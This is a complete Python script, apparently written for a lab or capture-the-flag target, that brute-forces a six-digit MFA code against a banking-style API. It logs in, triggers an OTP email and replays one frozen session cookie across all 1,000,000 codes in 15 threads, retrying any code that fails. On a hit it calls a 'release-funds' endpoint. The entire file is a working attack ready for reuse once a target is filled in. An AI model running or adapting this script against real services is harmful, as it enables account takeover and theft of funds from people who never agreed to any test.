#!/usr/bin/env python3
"""
MFA OTP bruteforcer (cookie replay).
Replays one frozen cookie across 000000-999999 until verify succeeds,
then calls the success endpoint. Re-queues on error so no code is skipped.
"""
import requests, urllib3, threading
from queue import Queue
urllib3.disable_warnings()

# ---- fill in per target ----
B          = "https://TARGET_IP:PORT"
LOGIN_EP   = "/api/bank-login"
OTP_EP     = "/api/send-2fa"
VERIFY_EP  = "/api/verify-2fa"
SUCCESS_EP = "/api/release-funds"
LOGIN_JSON = {"account_id": "", "pin": ""}
OTP_JSON   = {"otp_email": ""}
THREADS    = 15
# ----------------------------

s = requests.Session(); s.verify = False
print("login:", s.post(B + LOGIN_EP, json=LOGIN_JSON).json())
print("otp  :", s.post(B + OTP_EP,   json=OTP_JSON).json())

cookie = {"session": s.cookies.get("session")}          # freeze it
found  = threading.Event()
q = Queue()
for n in range(1000000):
    q.put(f"{n:06d}")

def worker():
    sess = requests.Session(); sess.verify = False
    while not found.is_set():
        try:
            code = q.get_nowait()
        except Exception:
            return
        try:
            j = sess.post(B + VERIFY_EP, json={"code": code},
                          cookies=cookie, timeout=10).json()
            if j.get("success"):
                found.set()
                print("\nCODE FOUND:", code)
                print(sess.post(B + SUCCESS_EP, json={}, cookies=cookie).text)
                return
        except Exception:
            q.put(code)                                 # error -> retry, never skip
        if int(code) % 2000 == 0:
            print("at", code, " left:", q.qsize(), end="\r")

threads = [threading.Thread(target=worker) for _ in range(THREADS)]
for t in threads: t.start()
for t in threads: t.join()
if not found.is_set():
    print("\nQueue empty, no hit.")